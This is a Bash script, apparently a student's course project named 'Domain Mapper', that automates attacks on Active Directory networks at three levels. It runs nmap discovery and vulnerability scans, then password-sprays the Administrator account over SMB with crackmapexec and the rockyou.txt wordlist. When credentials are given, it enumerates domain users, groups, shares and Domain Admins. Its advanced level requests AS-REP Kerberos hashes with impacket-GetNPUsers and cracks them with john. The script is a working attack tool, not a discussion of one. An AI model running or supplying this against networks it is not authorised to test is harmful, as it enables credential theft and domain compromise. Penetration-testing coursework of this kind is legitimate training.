#!/bin/bash

# Name: Omri Sharvit, Student Code: s2, Class code: TMagen77347, Lecturer: Eliran Berkovich

# Checking if the user is root "admin privileges"
user_uid=$(id -u)
if [[ "$user_uid" -eq 0 ]]; then
    echo "[+] Root privileges confirmed."
else
    echo "[-] The script must run with the root account, please try again" | tee -a "./error.log" 2>/dev/null
    exit 1
fi




# ==============================================================================
# Welcome message
# ==============================================================================
show_welcome() 
{
    echo "========================================================================"
    echo "              WELCOME TO PROJECT DOMAIN MAPPER           "
    echo "========================================================================"
}

#creating a folder for the current run
create_run_folder() {
    local level_tag="$1"
    ts=$(date +'%d-%m-%Y_%H-%M-%S')
    run_dir="./${ts}_${level_tag}_run"
    mkdir -p "$run_dir"
    report_txt="$run_dir/report_${ts}_${level_tag}.txt"
    report_pdf="$run_dir/report_${ts}_${level_tag}.pdf"
    echo "[+] Created folder: $run_dir"
}

#function for getting the infomration on the targert and more specifics from the user, such as
#the target's network range, domain name and credentials, password list and the level of the scan
#the user wants to use.
user_input()
{
	echo "========================================"
	echo "THIS IS THE USER INPUT STAGE"
	echo "========================================"
	read -p "[+] Please enter the target's network range: " target
	
	# Validate single IPv4, CIDR (/0-/32), or last-octet range (-0..-255)
    ip_octet="(25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)"
    ipv4_addr="(${ip_octet}\.){3}${ip_octet}"
    cidr_mask="/(3[0-2]|[12]?[0-9])"
    octet_range="-${ip_octet}"

    if [[ "$target" =~ ^${ipv4_addr}(${cidr_mask}|${octet_range})?$ ]]; 
		then
			echo "[+] Valid target: $target"
		else
			echo "[-] Invalid target input. Use an IPv4 address, CIDR (e.g. /24), or last-octet range."
        exit 1
    fi
	#domain name of the target
	read -p "[+] Please enter the domain name of the target: " domain_name
	#User choose if to provide an active directory credentials which is optional and can
	#only be used in advanced level.
	read -p "[+] Do you have Active Directory Credentials to provide? [Y/N]? " ad_answer
	
	if [[ "${ad_answer,,}" == "y" ]];
		then
			read -p "[+] Please provide the Active Directory Username: " ad_user
			read -p "[+] Please provide the Active Directory Password: " ad_pass
		else
			echo "[-] You have chose not to provide Active Directory Credentials, continuing to the next question..."
	fi

    read -p "[+] Do you have a password list to provide? [Y/N]? " pass_answer
    #There is a password file created before handed for the test called passlist
    if [[ "${pass_answer,,}" == "y" ]];
		then
			read -p "[+] Please provide the full path of the password list file: " pass_file
		else
			echo "[-] You have chose not to provide a password list, rockyou.txt will be used."
			pass_file="/usr/share/wordlists/rockyou.txt"
	fi
	
	read -p "[+] Please choose the level [1]Basic/[2]Intermediate/[3]Advanced: " level
	
	#Here the user will choose the level which the three modes(scanning, enumeration and exploitation) 
	#will run on .
	
 if [[ "$level" == "1" ]]; then
        echo "[+] Proceeding to the Basic level..."
        create_run_folder "basic"
        basic_level
    elif [[ "$level" == "2" ]]; then
        echo "[+] Proceeding to the Intermediate level..."
        create_run_folder "intermediate"
        inter_level
    elif [[ "$level" == "3" ]]; then
        echo "[+] Proceeding to the Advanced level..."
        create_run_folder "advanced"
        adv_level
    fi
	
	
}


#function for the basic level of scanning, enumeration and exploitation
basic_level()
{
	echo "========================================"
	echo "THIS IS THE SCANNING STAGE OF THE BASIC LEVEL"
	echo "========================================"
	#basic scan with nmap scanning top ports on all the network
	nmap -Pn -oG "$run_dir/basic_scan.gnmap" "$target" >/dev/null
	grep "Status: Up" "$run_dir/basic_scan.gnmap" > "$run_dir/live_hosts.txt"
	echo "The targets that are live are:" | tee -a "$report_txt"
	cat "$run_dir/live_hosts.txt" | tee -a "$report_txt"

	echo "========================================"
	echo "THIS IS THE ENUMERATION STAGE OF THE BASIC LEVEL"
	echo "========================================"
	#scan to find the ip address of the domain controller and the dhcp server
	nmap -Pn -p 88,389 -sV "$target" --open -oG "$run_dir/dc_scan.gnmap" >/dev/null
	dc_ip=$(grep -E "389/open|88/open" "$run_dir/dc_scan.gnmap" | awk '{print $2}')
	echo "Domain Controller IP: $dc_ip" | tee -a "$report_txt"
	nmap -Pn -sU -p 67 --open -oG "$run_dir/dhcp_scan.gnmap" "$target" >/dev/null
	grep "67/open" "$run_dir/dhcp_scan.gnmap" | tee -a "$report_txt"

	echo "========================================"
	echo "THIS IS THE EXPLOITATION STAGE OF THE BASIC LEVEL"
	echo "========================================"
	#finding the vulnerabilities of the target 
	nmap -Pn --script vuln -oN "$run_dir/basic_vuln.nmap" "$target" >/dev/null
	grep -iE "Nmap scan report for|vulnerable|cve-" "$run_dir/basic_vuln.nmap" > "$run_dir/basic_vuln_filtered.txt"
	cat "$run_dir/basic_vuln_filtered.txt" | tee -a "$report_txt"
}


#function for the intermediate level of scanning, enumeration and exploitation
inter_level()
{
	echo "========================================"
	echo "THIS IS THE SCANNING STAGE OF THE INTERMEDIATE LEVEL"
	echo "========================================"
	#basic scan together with all the 65535 ports
	nmap -Pn -p- -oG "$run_dir/inter_all_tcp.gnmap" "$target" >/dev/null
	grep "Ports:" "$run_dir/inter_all_tcp.gnmap" > "$run_dir/inter_open_tcp.txt"
	cat "$run_dir/inter_open_tcp.txt" | tee -a "$report_txt"
	
	echo "========================================"
	echo "THIS IS THE ENUMERATION STAGE OF THE INTERMEDIATE LEVEL"
	echo "========================================"
	#the basic enumration domain ip , sv scan and dhcp ip if existed.
	nmap -Pn -p 88,389 -sV "$target" --open -oG "$run_dir/dc_scan.gnmap" >/dev/null
	dc_ip=$(grep -E "389/open|88/open" "$run_dir/dc_scan.gnmap" | awk '{print $2}')
	echo "Domain Controller IP: $dc_ip" | tee -a "$report_txt"
	nmap -Pn -sU -p 67 --open -oG "$run_dir/dhcp_scan.gnmap" "$target" >/dev/null
	grep "67/open" "$run_dir/dhcp_scan.gnmap" | tee -a "$report_txt"

	# Intermediate enumeration scan on, ftp, ssh , smb, winrm , ldap and rdp
	#and 3 more nse scripts on the target
	nmap -Pn -p 21,22,139,445,5985,5986,3389,389,636 -sV --open -oG "$run_dir/inter_services.gnmap" "$target" >/dev/null
	grep "Ports:" "$run_dir/inter_services.gnmap" > "$run_dir/inter_services.txt"
	cat "$run_dir/inter_services.txt" | tee -a "$report_txt"

	nmap -Pn -p 445 --script=smb-enum-shares -oN "$run_dir/inter_shares.nmap" "$target" >/dev/null
	grep -E "Nmap scan report for|^\||^\|_" "$run_dir/inter_shares.nmap" > "$run_dir/inter_shares_filtered.txt"
	cat "$run_dir/inter_shares_filtered.txt" | tee -a "$report_txt"

	# add more nse scripts smb-os-discovery, ldap-rootdse, smb-vuln-ms17-010
	nmap -Pn --script=smb-os-discovery,ldap-rootdse,smb-vuln-ms17-010 -oN "$run_dir/inter_nse.nmap" "$target" >/dev/null
	grep -E "Nmap scan report for|^\||^\|_" "$run_dir/inter_nse.nmap" > "$run_dir/inter_nse_filtered.txt"
	cat "$run_dir/inter_nse_filtered.txt" | tee -a "$report_txt"
	
	echo "========================================"
	echo "THIS IS THE EXPLOITATION STAGE OF THE INTERMEDIATE LEVEL"
	echo "========================================"
	#Basic exploitation run Nmap vulnerability scan pretty simple
	nmap -Pn --script vuln -oN "$run_dir/basic_vuln.nmap" "$target" >/dev/null
	grep -iE "Nmap scan report for|vulnerable|cve-" "$run_dir/basic_vuln.nmap" > "$run_dir/basic_vuln_filtered.txt"
	cat "$run_dir/basic_vuln_filtered.txt" | tee -a "$report_txt"

	#Intermediate exploitation, password spray against domain user using chosen password list
	spray_pass="${pass_file:-/usr/share/wordlists/rockyou.txt}"
	crackmapexec smb "$target" -u "Administrator" -p "$spray_pass" --continue-on-success > "$run_dir/inter_crackmap.txt"
	grep -iE "\[\+\]|Pwn3d!" "$run_dir/inter_crackmap.txt" | tee -a "$report_txt"
}


#function for the advanced level of scanning, enumeration and exploitation
adv_level()
{
	echo "========================================"
	echo "THIS IS THE SCANNING STAGE OF THE ADVANCED LEVEL"
	echo "========================================"
	# doing the basic scanning and intermediate scanning while adding a udp scan
	nmap -Pn -sS -sU -p- -oG "$run_dir/adv_scan.gnmap" "$target" >/dev/null
	grep -E "Ports:|open/udp" "$run_dir/adv_scan.gnmap" > "$run_dir/adv_udp_open.txt"
	cat "$run_dir/adv_udp_open.txt" | tee -a "$report_txt"
	
	echo "========================================"
	echo "THIS IS THE ENUMERATION STAGE OF THE ADVANCED LEVEL"
	echo "========================================"
	#the basic enumration domain ip , sv scan and dhcp ip if existed.
	nmap -Pn -p 88,389 -sV "$target" --open -oG "$run_dir/dc_scan.gnmap" >/dev/null
	dc_ip=$(grep -E "389/open|88/open" "$run_dir/dc_scan.gnmap" | awk '{print $2}')
	echo "Domain Controller IP: $dc_ip" | tee -a "$report_txt"
	nmap -Pn -sU -p 67 --open -oG "$run_dir/dhcp_scan.gnmap" "$target" >/dev/null
	grep "67/open" "$run_dir/dhcp_scan.gnmap" | tee -a "$report_txt"

	# Intermediate enumeration scan on, ftp, ssh , smb, winrm , ldap and rdp
	#and 3 more nse scripts on the target
	nmap -Pn -p 21,22,139,445,5985,5986,3389,389,636 --open -oG "$run_dir/inter_services.gnmap" "$target" >/dev/null
	grep "Ports:" "$run_dir/inter_services.gnmap" > "$run_dir/inter_services.txt"
	cat "$run_dir/inter_services.txt" | tee -a "$report_txt"

	nmap -Pn -p 445 --script=smb-enum-shares -oN "$run_dir/inter_shares.nmap" "$target" >/dev/null
	grep -E "Nmap scan report for|^\||^\|_" "$run_dir/inter_shares.nmap" > "$run_dir/inter_shares_filtered.txt"
	cat "$run_dir/inter_shares_filtered.txt" | tee -a "$report_txt"

	nmap -Pn --script=smb-os-discovery,ldap-rootdse,smb-vuln-ms17-010 -oN "$run_dir/inter_nse.nmap" "$target" >/dev/null
	grep -E "Nmap scan report for|^\||^\|_" "$run_dir/inter_nse.nmap" > "$run_dir/inter_nse_filtered.txt"
	cat "$run_dir/inter_nse_filtered.txt" | tee -a "$report_txt"

	enum_users_file="$run_dir/enum_users.txt"
	: > "$enum_users_file"

	#Advanced enumeration (only if AD credentials were entered)
	if [[ -n "$ad_user" && -n "$ad_pass" ]]; 
		then
			# list of all the users on the target
			crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" --users > "$run_dir/adv_users.txt"
			grep -E "\[\+\]|-" "$run_dir/adv_users.txt" | tee -a "$report_txt"
			awk '$1 == "SMB" && $4 ~ /^\[\+\]/ { print $NF }' "$run_dir/adv_users.txt" | sort -u > "$enum_users_file"

			# list of the groups on the target
			crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" --groups > "$run_dir/adv_groups.txt"
			grep -E "\[\+\]|-" "$run_dir/adv_groups.txt" | tee -a "$report_txt"

			# list of the shares on the target
			crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" --shares > "$run_dir/adv_shares.txt"
			grep -E "\[\+\]|READ|WRITE" "$run_dir/adv_shares.txt" | tee -a "$report_txt"

			# password policy
			crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" --pass-pol > "$run_dir/adv_passpol.txt"
			grep -E "\[\+\]|Minimum password|Lockout|complexity" "$run_dir/adv_passpol.txt" | tee -a "$report_txt"

			# list of users who are disabled
			crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" -X 'Get-ADUser -Filter * | ?{$_.enabled -like "false"} | select -Property name' > "$run_dir/adv_disabled.txt"
			grep -vE "^\s*$|^\s*name\s*$|^\s*-+\s*$|SMB\s" "$run_dir/adv_disabled.txt" | tee -a "$report_txt"

			# list of users who password never expires
			crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" -X 'Get-ADUser -Filter * -Properties PasswordNeverExpires | ?{$_.PasswordNeverExpires -eq "True"}| select -Property name' > "$run_dir/adv_never_expires.txt"
			grep -vE "^\s*$|^\s*name\s*$|^\s*-+\s*$|SMB\s" "$run_dir/adv_never_expires.txt" | tee -a "$report_txt"

			# list of users who are members in the Domain Admins Group
			crackmapexec smb "$target" -u "$ad_user" -p "$ad_pass" -X 'Get-ADGroupMember -Identity "Domain Admins" | select -Property name' > "$run_dir/adv_domain_admins.txt"
			grep -vE "^\s*$|^\s*name\s*$|^\s*-+\s*$|SMB\s" "$run_dir/adv_domain_admins.txt" | tee -a "$report_txt"
		else
			echo "[-] Skipping AD enumeration (no Active Directory credentials provided)." | tee -a "$report_txt"
	fi
	
	echo "========================================"
	echo "THIS IS THE EXPLOITATION STAGE OF THE ADVANCED LEVEL"
	echo "========================================"
	#Basic exploitation finding the vulnerabilities of the target 
	nmap -Pn --script vuln -oN "$run_dir/basic_vuln.nmap" "$target" >/dev/null
	grep -iE "Nmap scan report for|vulnerable|cve-" "$run_dir/basic_vuln.nmap" > "$run_dir/basic_vuln_filtered.txt"
	cat "$run_dir/basic_vuln_filtered.txt" | tee -a "$report_txt"

	#Intermediate exploitation, password spray against domain user using chosen password list
	spray_pass="${pass_file:-/usr/share/wordlists/rockyou.txt}"
	crackmapexec smb "$target" -u "Administrator" -p "$spray_pass" --continue-on-success > "$run_dir/inter_crackmap.txt"
	grep -iE "\[\+\]|Pwn3d!" "$run_dir/inter_crackmap.txt" | tee -a "$report_txt"

	#Advanced exploitation request Kerberos tickets and crack with chosen password list
	asrep_wordlist="${pass_file:-/usr/share/wordlists/rockyou.txt}"
	if [[ -s "$enum_users_file" ]]; 
		then
			impacket-GetNPUsers "${domain_name}/" -usersfile "$enum_users_file" -dc-ip "$target" -request -format john -outputfile "$run_dir/asrep_hashes.txt" > "$run_dir/getnpusers_out.txt"
			grep -E "^\$krb5asrep\$|\[\+\]" "$run_dir/getnpusers_out.txt" | tee -a "$report_txt"
			john --format=krb5asrep --wordlist="$asrep_wordlist" "$run_dir/asrep_hashes.txt" > "$run_dir/john_asrep.txt" 2>/dev/null
			john --show --format=krb5asrep "$run_dir/asrep_hashes.txt" | tee -a "$report_txt"
		else
			echo "[-] Skipping AS-REP roasting (no enumerated users found in $enum_users_file)." | tee -a "$report_txt"
	fi
}


#this function will convert the report text file of all the modes that ran
#and convert it to a pdf file.
pdf_conv()
{
	echo "========================================"
	echo "THIS IS THE RESULT STAGE"
	echo "========================================"
	pdf_file="$run_dir/report.pdf"
	enscript -B -q "$report_txt" -o - | ps2pdf -q - "$pdf_file" >/dev/null 2>&1
	echo "PDF conversion completed: $pdf_file"
}



#this here is the creativity just a summary of the run with some info.
summary()
{
	local elapsed="$SECONDS"
	local mins=$((elapsed / 60))
	local secs=$((elapsed % 60))
	local pdf_name="$run_dir/report.pdf"
	local level_label

	case "${level:-}" in
		1) level_label="1 - Basic" ;;
		2) level_label="2 - Intermediate" ;;
		3) level_label="3 - Advanced" ;;
		"") level_label="N/A" ;;
		*) level_label="${level}" ;;
	esac

	echo "========================================"
	echo "SUMMARY"
	echo "========================================"
	echo "Target      : ${target:-N/A}"
	echo "Domain Name : ${domain_name:-N/A}"
	echo "Scan Level  : ${level_label}"
	echo "Total Time  : ${mins}m ${secs}s"
	echo "PDF File    : $pdf_name"
	echo "========================================"
}


show_welcome
user_input
pdf_conv
summary




